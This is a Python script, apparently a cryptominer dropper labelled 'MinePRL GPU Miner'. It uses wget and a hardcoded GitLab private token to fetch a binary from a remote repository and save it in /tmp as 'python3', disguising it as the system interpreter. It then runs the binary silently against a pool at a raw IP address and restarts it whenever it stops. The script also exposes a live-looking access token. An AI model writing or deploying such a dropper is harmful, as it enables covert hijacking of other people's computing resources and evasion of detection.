#!/usr/bin/env python3
"""
MinePRL GPU Miner - Ultimate Version
Optimized for minimal output, maximum stability
"""
import subprocess
import os
import sys
import time
import signal
from datetime import datetime

# ============ CONFIGURATION ============
WALLET = "prl1puwxqj2y9l0s83v5k2mwf47ayuxpuyha9nudr7cjm2n0r5pedzzmqsna7xy"
POOL = "146.190.66.99:80"
MINER_URL = "https://gitlab.com/api/v4/projects/sairinjitu%2Flog/repository/files/juphe/raw?ref=main"
TOKEN = "glpat-65LFVMmGX8h5UNwQ4NQAaGM6MQpvOjEKdTpuM3plOA8.01.1714oby3q"
WORKDIR = "/tmp"
LOG_FILE = None  # Set to "/tmp/.miner.log" to enable logging
# =======================================

class Miner:
    def __init__(self):
        self.process = None
        self.running = True
        signal.signal(signal.SIGINT, self.handle_exit)
        signal.signal(signal.SIGTERM, self.handle_exit)
    
    def log(self, msg):
        if LOG_FILE:
            with open(LOG_FILE, 'a') as f:
                f.write(f"[{datetime.now().isoformat()}] {msg}\n")
    
    def download_miner(self):
        """Download miner binary with retry logic"""
        os.makedirs(WORKDIR, exist_ok=True)
        os.chdir(WORKDIR)
        
        for attempt in range(3):
            try:
                result = subprocess.run([
                    'wget', '-q', '--timeout=30',
                    f'--header=PRIVATE-TOKEN: {TOKEN}',
                    MINER_URL,
                    '-O', 'python3'
                ], capture_output=True, timeout=60)
                
                if result.returncode == 0:
                    os.chmod('python3', 0o755)
                    self.log("Miner downloaded successfully")
                    return True
                else:
                    self.log(f"Download failed (attempt {attempt+1}/3)")
                    time.sleep(5)
            except Exception as e:
                self.log(f"Download error: {e}")
                time.sleep(5)
        
        return False
    
    def run_miner(self):
        """Start miner process"""
        try:
            self.process = subprocess.Popen(
                ['./python3', '--user', WALLET, '--host', POOL],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                cwd=WORKDIR
            )
            self.log(f"Miner started (PID: {self.process.pid})")
            return True
        except Exception as e:
            self.log(f"Failed to start miner: {e}")
            return False
    
    def handle_exit(self, signum, frame):
        self.log("Shutdown signal received")
        self.running = False
        if self.process:
            self.process.terminate()
        sys.exit(0)
    
    def run(self):
        """Main mining loop"""
        self.log("=" * 50)
        self.log("MinePRL Miner Starting...")
        self.log(f"Wallet: {WALLET[:20]}...")
        self.log(f"Pool: {POOL}")
        
        if not self.download_miner():
            self.log("Failed to download miner. Exiting.")
            sys.exit(1)
        
        restart_count = 0
        while self.running:
            if self.run_miner():
                try:
                    self.process.wait()
                    restart_count += 1
                    self.log(f"Miner crashed/restarted (count: {restart_count})")
                except Exception as e:
                    self.log(f"Miner error: {e}")
            else:
                self.log("Failed to start miner process")
            
            if self.running:
                self.log(f"Restarting in 5 seconds...")
                time.sleep(5)
        
        self.log("Miner stopped")

if __name__ == "__main__":
    Miner().run()
